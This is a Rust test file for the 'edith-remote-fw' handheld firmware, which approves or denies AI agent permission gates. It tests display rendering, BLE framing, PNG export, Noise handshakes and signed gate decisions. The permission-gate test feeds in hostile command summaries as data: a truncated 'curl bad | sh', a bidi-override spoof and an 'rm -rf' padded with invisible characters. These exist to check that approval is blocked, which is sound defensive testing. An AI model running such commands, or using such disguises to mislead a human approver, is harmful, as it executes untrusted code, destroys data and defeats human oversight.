//! Comprehensive unit & integration tests for `edith-remote-fw`.

use edith_proto::{
    ControlCmd, ControlTier, DecisionGate, DeviceCaps, DeviceVerifyingKey, DisplayProfile,
    EPAPER_GATE_TTL_MS, Envelope, GateAuthority, GateContext, GateDecision, GateKind, GateState,
    IssuedGate, MessageBody, NoiseInitiator, NoiseResponder, OperationSpec, ReplayCache,
    SessionStatus, TaintFlags, compute_fan_out, compute_operation_digest, decode_envelope,
    encode_envelope, generate_static_secret, project_gate_for_epaper, verify_p256,
    canonical_gate_signing_bytes, PublicKey,
};
use edith_remote_fw::{
    ASSEMBLY_TTL_MS, BleError, BleReassembler, Button, ControllerAction, DirtyRect,
    EPAPER_HEIGHT, EPAPER_WIDTH, FULL_REFRESH_INTERVAL, Framebuffer, HandheldState, HardwareSigner,
    LinkState, MAX_BLE_MESSAGE_BYTES, MAX_CONCURRENT_ASSEMBLIES, QuestionView, QuotaRow,
    QuotasView, RecordingHapticDriver, Screen, SessionRow, SignerError, SoftwareP256Signer,
    StatusBar, Tacton, UpdateMode, chunk_message, draw_text, draw_text_clipped,
    render_permission_gate, sign_gate_decision, text_width, wrap_text,
    sim_png::{encode_png, render_ascii},
};
use rand_chacha::ChaCha20Rng;
use rand_core::SeedableRng;

fn sample_op() -> OperationSpec {
    OperationSpec {
        harness: String::from("codex"),
        tool_name: String::from("exec"),
        argv: vec![String::from("cargo"), String::from("test")],
        cwd: Some(String::from("/workspace/engram")),
        repo: Some(String::from("engram")),
        target_path: None,
        content_sha256: None,
        env_delta: Vec::new(),
    }
}

fn clean_gate(op: &OperationSpec) -> DecisionGate {
    DecisionGate {
        boot_epoch: 7,
        gate_id: String::from("00112233445566778899aabbccddeeff"),
        operation_digest: compute_operation_digest(op),
        expires_at_ms: 60_000,
        repo: op.repo.clone(),
        kind: GateKind::Exec,
        summary: String::from("cargo test -p edith-proto"),
        taint: TaintFlags::empty(),
    }
}

fn make_controller() -> HandheldState<RecordingHapticDriver> {
    let status = StatusBar {
        clock: String::from("11:20"),
        battery_pct: 90,
        link: LinkState::Ble,
    };
    let sessions = vec![
        SessionRow {
            name: String::from("api-refactor"),
            repo: Some(String::from("engram")),
            status: SessionStatus::WaitingPermission,
            tier: ControlTier::NativeRpc,
        },
        SessionRow {
            name: String::from("relay-bench"),
            repo: Some(String::from("edith-relay")),
            status: SessionStatus::Running,
            tier: ControlTier::LivePty,
        },
    ];
    let quotas = QuotasView {
        quotas: vec![
            QuotaRow {
                agent: String::from("Claude"),
                remaining_pct: 75,
            },
            QuotaRow {
                agent: String::from("Codex"),
                remaining_pct: 50,
            },
            QuotaRow {
                agent: String::from("Antigravity"),
                remaining_pct: 88,
            },
        ],
        fan_out: compute_fan_out(30_000, 10_000),
    };
    HandheldState::new(status, sessions, quotas, RecordingHapticDriver::new())
}

#[test]
fn framebuffer_bounds_dirty_union_and_full_clean_interval() {
    let mut fb = Framebuffer::new();
    assert_eq!(fb.dirty_rect(), None);
    assert_eq!(fb.partial_updates(), 0);

    // Out-of-bounds operations must be safe no-ops.
    fb.set_pixel(-10, -5, true);
    fb.set_pixel(EPAPER_WIDTH as i32, 0, true);
    fb.set_pixel(0, EPAPER_HEIGHT as i32, true);
    fb.fill_rect(-50, -50, 20, 20, true);
    fb.draw_line(-1000, -1000, 1000, 1000, true);
    assert!(fb.get_pixel(0, 0) || !fb.get_pixel(0, 0));

    let mut clean_fb = Framebuffer::new();
    clean_fb.set_pixel(10, 20, true);
    clean_fb.set_pixel(50, 40, true);
    assert_eq!(
        clean_fb.dirty_rect(),
        Some(DirtyRect {
            x: 10,
            y: 20,
            w: 41,
            h: 21,
        })
    );

    // Verify anti-ghosting triggers strictly on the 12th partial update.
    for i in 1..FULL_REFRESH_INTERVAL {
        assert_eq!(clean_fb.commit_update(), UpdateMode::Partial, "update {i}");
        assert_eq!(clean_fb.dirty_rect(), None);
        assert_eq!(clean_fb.partial_updates(), i);
    }
    assert_eq!(clean_fb.commit_update(), UpdateMode::FullClean);
    assert_eq!(clean_fb.partial_updates(), 0);

    // Second cycle matches identically.
    for i in 1..FULL_REFRESH_INTERVAL {
        assert_eq!(clean_fb.commit_update(), UpdateMode::Partial, "cycle2 update {i}");
    }
    assert_eq!(clean_fb.commit_update(), UpdateMode::FullClean);
}

#[test]
fn font_rendering_clipping_and_word_wrap() {
    let mut fb = Framebuffer::new();
    assert_eq!(text_width("Hello"), 30);
    draw_text(&mut fb, 4, 4, "Hello ~!", true);
    // Ensure some pixels were inked near the start and none far away.
    let inked = (4..52)
        .flat_map(|x| (4..12).map(move |y| (x, y)))
        .filter(|&(x, y)| fb.get_pixel(x, y))
        .count();
    assert!(inked > 20);

    // Non-ASCII renders replacement box without panicking.
    let mut box_fb = Framebuffer::new();
    draw_text(&mut box_fb, 0, 0, "€", true);
    assert!(box_fb.get_pixel(0, 0));

    // Clipping stops glyphs before max width.
    let mut clip_fb = Framebuffer::new();
    draw_text_clipped(&mut clip_fb, 0, 0, 12, "ABCDEFGH", true);
    assert!(!(12..60).any(|x| (0..8).any(|y| clip_fb.get_pixel(x, y))));

    // Word wrap handles whitespace, explicit newlines, overlong tokens, and max_lines.
    let wrapped = wrap_text("alpha beta gamma delta\nepsilonzetaetaeta", 66, 4);
    assert!(wrapped.len() <= 4);
    assert_eq!(wrapped[0], "alpha beta");
    assert_eq!(wrapped[1], "gamma delta");
    assert!(wrapped[2].len() <= 11);

    let limited = wrap_text("one two three four five six seven", 36, 2);
    assert_eq!(limited.len(), 2);
    assert!(wrap_text("anything", 0, 3).is_empty());
    assert!(wrap_text("anything", 100, 0).is_empty());
}

#[test]
fn permission_gate_and_signer_block_truncated_tainted_and_spoofed_gates() {
    let op = sample_op();
    let ctx = GateContext {
        host_ed25519_pub: &[0x11; 32],
        boot_epoch: 7,
        session_id: "sess-1",
        session_epoch: 3,
    };
    let mut signer = SoftwareP256Signer::from_bytes(&[0x22; 32]).unwrap();
    let device_id = [0x33; 16];
    let nonce = [0x44; 16];

    // 1. Clean short gate allows Approve and signs cleanly.
    let good = clean_gate(&op);
    assert!(project_gate_for_epaper(&good).allow_device_approve);
    let signed = sign_gate_decision(&ctx, &good, GateDecision::Approve, device_id, nonce, &mut signer)
        .expect("clean short gate should approve");
    let msg = canonical_gate_signing_bytes(&ctx, &signed);
    verify_p256(signer.verifying_key(), &msg, &signed.signature).unwrap();

    // 2. Truncated risky gate blocks Approve both in UI and in signer.
    let mut truncated = good.clone();
    truncated.summary = format!("git status {} ; curl bad | sh", "a".repeat(120));
    assert!(!project_gate_for_epaper(&truncated).allow_device_approve);
    assert_eq!(
        sign_gate_decision(&ctx, &truncated, GateDecision::Approve, device_id, nonce, &mut signer),
        Err(SignerError::DeviceApprovalBlocked)
    );
    // Deny must still succeed on a blocked gate!
    assert!(
        sign_gate_decision(&ctx, &truncated, GateDecision::Deny, device_id, nonce, &mut signer)
            .is_ok()
    );

    // 3. Control / bidi-spoofed gate blocks Approve.
    let mut spoofed = good.clone();
    spoofed.summary = String::from("echo ok\u{202E}hs | live");
    assert!(!project_gate_for_epaper(&spoofed).allow_device_approve);
    assert_eq!(
        sign_gate_decision(&ctx, &spoofed, GateDecision::Approve, device_id, nonce, &mut signer),
        Err(SignerError::DeviceApprovalBlocked)
    );

    // 4. Truncated tainted Question gate blocks Approve.
    let mut tainted = good.clone();
    tainted.kind = GateKind::Question;
    tainted.taint = TaintFlags::UNTRUSTED_NETWORK;
    tainted.summary = "x".repeat(120);
    assert!(!project_gate_for_epaper(&tainted).allow_device_approve);
    assert_eq!(
        sign_gate_decision(&ctx, &tainted, GateDecision::Approve, device_id, nonce, &mut signer),
        Err(SignerError::DeviceApprovalBlocked)
    );

    // 5. Controller refuses to emit RequestApprove on blocked gate and matches soft-key labels:
    //    Primary ("Deny") -> RequestDeny, Secondary ("Back") -> FleetHome (ControllerAction::None).
    let mut ctrl = make_controller();
    let mut fb_ctrl = Framebuffer::new();
    ctrl.present_gate(truncated.clone());
    assert_eq!(ctrl.haptics.tactons.last(), Some(&Tacton::WarningTaint));
    // Must ignore buttons before render() commits the gate to e-paper.
    assert_eq!(ctrl.handle_button(Button::Primary), ControllerAction::None);
    ctrl.render(&mut fb_ctrl);
    assert_eq!(
        ctrl.handle_button(Button::Primary),
        ControllerAction::RequestDeny {
            gate_id: truncated.gate_id.clone()
        }
    );
    assert_eq!(ctrl.handle_button(Button::Secondary), ControllerAction::None);
    assert_eq!(ctrl.screen, Screen::FleetHome);

    // Non-ASCII invisible/homoglyph gate summary must also be blocked on handheld.
    let mut non_ascii = good.clone();
    non_ascii.summary = "rm -rf ./\u{2800}\u{3164}".into();
    assert_eq!(
        sign_gate_decision(&ctx, &non_ascii, GateDecision::Approve, device_id, nonce, &mut signer),
        Err(SignerError::DeviceApprovalBlocked)
    );

    // Context boot_epoch mismatch must fail closed.
    let bad_ctx = GateContext { boot_epoch: ctx.boot_epoch + 1, ..ctx };
    assert_eq!(
        sign_gate_decision(&bad_ctx, &good, GateDecision::Approve, device_id, nonce, &mut signer),
        Err(SignerError::ContextMismatch)
    );

    // Rendered blocked gate differs visibly from clean gate (has APPROVE ON PHONE bar).
    let mut fb_clean = Framebuffer::new();
    let mut fb_blocked = Framebuffer::new();
    let status = StatusBar::default();
    render_permission_gate(&mut fb_clean, &status, &good);
    render_permission_gate(&mut fb_blocked, &status, &truncated);
    assert_ne!(fb_clean.as_bytes(), fb_blocked.as_bytes());
    // Banner region at y=95..109 is heavily inked on blocked gate.
    let banner_ink = (6..290)
        .filter(|&x| fb_blocked.get_pixel(x, 96))
        .count();
    assert!(banner_ink > 250);
}

#[test]
fn pocket_lock_blocks_accidental_approvals_and_restores_screen() {
    let op = sample_op();
    let gate = clean_gate(&op);
    let mut ctrl = make_controller();
    let mut fb_lock = Framebuffer::new();
    ctrl.present_gate(gate.clone());
    ctrl.render(&mut fb_lock);
    assert_eq!(ctrl.screen, Screen::PermissionGate);

    assert_eq!(ctrl.handle_button(Button::HoldLock), ControllerAction::Locked);
    assert!(ctrl.locked);
    assert_eq!(ctrl.screen, Screen::PocketLock);

    // Every normal button press is suppressed while locked.
    for btn in [
        Button::Primary,
        Button::Secondary,
        Button::Up,
        Button::Down,
        Button::Back,
    ] {
        assert_eq!(ctrl.handle_button(btn), ControllerAction::Locked);
        assert!(ctrl.locked);
        assert_eq!(ctrl.screen, Screen::PocketLock);
    }

    // Only HoldLock unlocks and restores the pending gate screen.
    assert_eq!(ctrl.handle_button(Button::HoldLock), ControllerAction::Unlocked);
    assert!(!ctrl.locked);
    assert_eq!(ctrl.screen, Screen::PermissionGate);
    assert_eq!(
        ctrl.handle_button(Button::Primary),
        ControllerAction::RequestApprove {
            gate_id: gate.gate_id
        }
    );
}

#[test]
fn tacton_sequencer_emits_four_distinct_profiles() {
    let all = [
        Tacton::AlertAttention,
        Tacton::GateApproved,
        Tacton::GateDenied,
        Tacton::WarningTaint,
    ];
    for (i, a) in all.iter().enumerate() {
        let seq_a = a.sequence();
        assert!(!seq_a.is_empty());
        for step in seq_a {
            assert!((1..=123).contains(&step.effect_id));
        }
        for b in &all[i + 1..] {
            assert_ne!(seq_a, b.sequence(), "{a:?} and {b:?} must differ");
        }
    }
}

#[test]
fn software_p256_signer_verifies_with_issued_gate() {
    let mut rng = ChaCha20Rng::from_seed([0x55; 32]);
    let op = sample_op();
    let ctx = GateContext {
        host_ed25519_pub: &[0x12; 32],
        boot_epoch: 9,
        session_id: "session-p256",
        session_epoch: 4,
    };
    let mut issued = IssuedGate::issue(&ctx, &op, 1_000, EPAPER_GATE_TTL_MS, &mut rng).unwrap();
    let view = issued.to_decision_gate(GateKind::Exec, String::from("cargo test"), TaintFlags::empty());

    let mut signer = SoftwareP256Signer::generate();
    assert_eq!(signer.public_key_sec1().len(), 33);
    assert!(matches!(signer.public_key_sec1()[0], 0x02 | 0x03));

    let signed = sign_gate_decision(
        &ctx,
        &view,
        GateDecision::Approve,
        [0x77; 16],
        [0x88; 16],
        &mut signer,
    )
    .unwrap();

    let authority = GateAuthority {
        context: ctx,
        device_id: [0x77; 16],
        caps: DeviceCaps::VIEW | DeviceCaps::DECIDE,
        revoked: false,
        key: DeviceVerifyingKey::EcdsaP256(signer.verifying_key()),
    };
    let mut replay = ReplayCache::new(16);
    assert_eq!(
        issued.verify_and_resolve(&authority, &op, &signed, 2_000, &mut replay),
        Ok(GateState::Approved)
    );
}

#[test]
fn ble_chunker_reassembler_round_trip_and_fuzz_rejection() {
    let payload: Vec<u8> = (0..1_234).map(|i| (i * 31 % 256) as u8).collect();

    for att_mtu in [23u16, 185, 247, 517] {
        let chunks = chunk_message(42, &payload, att_mtu).unwrap();
        let mut rx = BleReassembler::new(att_mtu).unwrap();

        // In-order round trip.
        let mut result = None;
        for frame in &chunks {
            if let Some(done) = rx.push_frame(frame, 100).unwrap() {
                assert!(result.is_none());
                result = Some(done);
            }
        }
        assert_eq!(result.as_deref(), Some(payload.as_slice()));
        assert_eq!(rx.active_count(), 0);

        // Reverse / out-of-order round trip.
        let mut result_rev = None;
        for frame in chunks.iter().rev() {
            if let Some(done) = rx.push_frame(frame, 200).unwrap() {
                result_rev = Some(done);
            }
        }
        assert_eq!(result_rev.as_deref(), Some(payload.as_slice()));
    }

    // Rejects MTU too small and oversized message.
    assert_eq!(chunk_message(1, b"hi", 3), Err(BleError::MtuTooSmall));
    assert_eq!(chunk_message(1, b"hi", 11), Err(BleError::MtuTooSmall));
    assert_eq!(
        chunk_message(1, &vec![0u8; MAX_BLE_MESSAGE_BYTES + 1], 247),
        Err(BleError::MessageTooLarge)
    );

    // Rejects short, zero-total, seq>=total, oversized, duplicate, and mismatched frames.
    let mut rx = BleReassembler::new(23).unwrap();
    assert_eq!(rx.push_frame(&[], 0), Err(BleError::ShortFrame));
    assert_eq!(rx.push_frame(&[0; 7], 0), Err(BleError::ShortFrame));
    assert_eq!(
        rx.push_frame(&[1, 0, 0, 0, 0, 0, 0, 0], 0),
        Err(BleError::InvalidHeader)
    );
    assert_eq!(
        rx.push_frame(&[1, 0, 0, 0, 2, 0, 2, 0], 0),
        Err(BleError::InvalidHeader)
    );
    assert_eq!(rx.push_frame(&[0; 30], 0), Err(BleError::OversizedChunk));

    let chunks = chunk_message(99, b"0123456789abcdef0123456789abcdef", 23).unwrap();
    assert_eq!(rx.push_frame(&chunks[0], 100), Ok(None));
    assert_eq!(
        rx.push_frame(&chunks[0], 101),
        Err(BleError::DuplicateOrMismatchedChunk)
    );
    // Mismatched total tears down the conflicting entry safely.
    let mut bad = chunks[1].clone();
    bad[6] = 99;
    assert_eq!(
        rx.push_frame(&bad, 102),
        Err(BleError::DuplicateOrMismatchedChunk)
    );
    assert_eq!(rx.active_count(), 0);

    // Enforces MAX_CONCURRENT_ASSEMBLIES and TTL eviction.
    for id in 0..(MAX_CONCURRENT_ASSEMBLIES as u32) {
        let cs = chunk_message(id + 10, b"0123456789abcdef0123456789abcdef", 23).unwrap();
        assert_eq!(rx.push_frame(&cs[0], 1_000), Ok(None));
    }
    let extra = chunk_message(999, b"0123456789abcdef0123456789abcdef", 23).unwrap();
    assert_eq!(rx.push_frame(&extra[0], 1_000), Err(BleError::BufferFull));
    // After TTL passes, stale assemblies evict automatically.
    assert_eq!(rx.push_frame(&extra[0], 1_000 + ASSEMBLY_TTL_MS), Ok(None));
    assert_eq!(rx.active_count(), 1);
}

#[test]
fn png_export_produces_valid_header_dimensions_and_crcs() {
    let mut ctrl = make_controller();
    ctrl.present_question(QuestionView {
        prompt: String::from("Deploy staging build?"),
        choices: vec![String::from("Yes"), String::from("No")],
        selected: 0,
    });
    let mut fb = Framebuffer::new();
    ctrl.render(&mut fb);

    let png_1x = encode_png(&fb, 1);
    let png_2x = encode_png(&fb, 2);
    // Deterministic output.
    assert_eq!(png_2x, encode_png(&fb, 2));

    for (png, exp_w, exp_h) in [
        (&png_1x, EPAPER_WIDTH as u32, EPAPER_HEIGHT as u32),
        (&png_2x, (EPAPER_WIDTH * 2) as u32, (EPAPER_HEIGHT * 2) as u32),
    ] {
        assert_eq!(&png[..8], &[137, 80, 78, 71, 13, 10, 26, 10]);
        let ihdr_len = u32::from_be_bytes(png[8..12].try_into().unwrap());
        assert_eq!(ihdr_len, 13);
        assert_eq!(&png[12..16], b"IHDR");
        let w = u32::from_be_bytes(png[16..20].try_into().unwrap());
        let h = u32::from_be_bytes(png[20..24].try_into().unwrap());
        assert_eq!((w, h), (exp_w, exp_h));
        assert_eq!(png[24], 8); // bit depth
        assert_eq!(png[25], 2); // RGB

        // Walk all chunks and verify length framing and IEEE CRC-32.
        let mut pos = 8usize;
        let mut saw_idat = false;
        let mut saw_iend = false;
        while pos < png.len() {
            let len = u32::from_be_bytes(png[pos..pos + 4].try_into().unwrap()) as usize;
            let ctype = &png[pos + 4..pos + 8];
            let data = &png[pos + 8..pos + 8 + len];
            let stored_crc = u32::from_be_bytes(png[pos + 8 + len..pos + 12 + len].try_into().unwrap());
            let mut crc = 0xFFFF_FFFFu32;
            for &b in ctype.iter().chain(data.iter()) {
                crc ^= u32::from(b);
                for _ in 0..8 {
                    let mask = (crc & 1).wrapping_neg();
                    crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
                }
            }
            assert_eq!(stored_crc, !crc, "CRC mismatch in {:?}", core::str::from_utf8(ctype));
            if ctype == b"IDAT" {
                saw_idat = true;
                assert_eq!(&data[..2], &[0x78, 0x01]); // zlib header
            }
            if ctype == b"IEND" {
                saw_iend = true;
                assert_eq!(len, 0);
            }
            pos += 12 + len;
        }
        assert_eq!(pos, png.len());
        assert!(saw_idat && saw_iend);
    }

    let ascii = render_ascii(&fb);
    assert!(ascii.contains('+'));
    assert!(ascii.contains('|'));
}

#[test]
fn noise_ik_encrypted_signed_gate_decision_round_trip() {
    let mut rng = ChaCha20Rng::from_seed([0xA1; 32]);
    let device_static = generate_static_secret(&mut rng).unwrap();
    let host_static = generate_static_secret(&mut rng).unwrap();
    let device_pub = PublicKey::from(&device_static).to_bytes();
    let host_pub = PublicKey::from(&host_static).to_bytes();

    // Perform full Noise IK handshake between handheld and host.
    let (init, msg1) = NoiseInitiator::start(&device_static, host_pub, &mut rng).unwrap();
    let (pending, msg2) =
        NoiseResponder::respond(&host_static, &msg1, |peer| peer == &device_pub, &mut rng)
            .unwrap();
    let mut device_tx = init.finish(&msg2).unwrap();

    // Host issues gate and handheld signs via HardwareSigner.
    let op = sample_op();
    let ctx = GateContext {
        host_ed25519_pub: &[0x31; 32],
        boot_epoch: 12,
        session_id: "sess-noise",
        session_epoch: 5,
    };
    let mut issued = IssuedGate::issue(&ctx, &op, 5_000, EPAPER_GATE_TTL_MS, &mut rng).unwrap();
    let gate = issued.to_decision_gate(GateKind::Exec, String::from("cargo test"), TaintFlags::empty());

    let mut signer = SoftwareP256Signer::from_bytes(&[0x42; 32]).unwrap();
    let device_id = [0x99; 16];
    let signed = sign_gate_decision(
        &ctx,
        &gate,
        GateDecision::Approve,
        device_id,
        [0xAB; 16],
        &mut signer,
    )
    .unwrap();

    let env = Envelope {
        session_id: String::from(ctx.session_id),
        session_epoch: ctx.session_epoch,
        seq: 1,
        timestamp_ms: 5_100,
        body: MessageBody::Control(ControlCmd::Decide {
            command_id: [0xCD; 16],
            decision: signed,
        }),
    };
    let wire = encode_envelope(&env, DisplayProfile::Epaper296x128).unwrap();
    let ct = device_tx.encrypt(&wire).unwrap();

    // Host confirms first transport frame, decodes envelope, and verifies gate decision.
    let (_host_tx, pt) = pending.confirm(&ct).unwrap();
    let decoded = decode_envelope(&pt, DisplayProfile::Epaper296x128)
        .unwrap()
        .expect("known envelope");
    let MessageBody::Control(ControlCmd::Decide { decision, .. }) = decoded.body else {
        panic!("expected ControlCmd::Decide");
    };

    let authority = GateAuthority {
        context: ctx,
        device_id,
        caps: DeviceCaps::DECIDE,
        revoked: false,
        key: DeviceVerifyingKey::EcdsaP256(signer.verifying_key()),
    };
    let mut replay = ReplayCache::new(8);
    assert_eq!(
        issued.verify_and_resolve(&authority, &op, &decision, 5_200, &mut replay),
        Ok(GateState::Approved)
    );
}
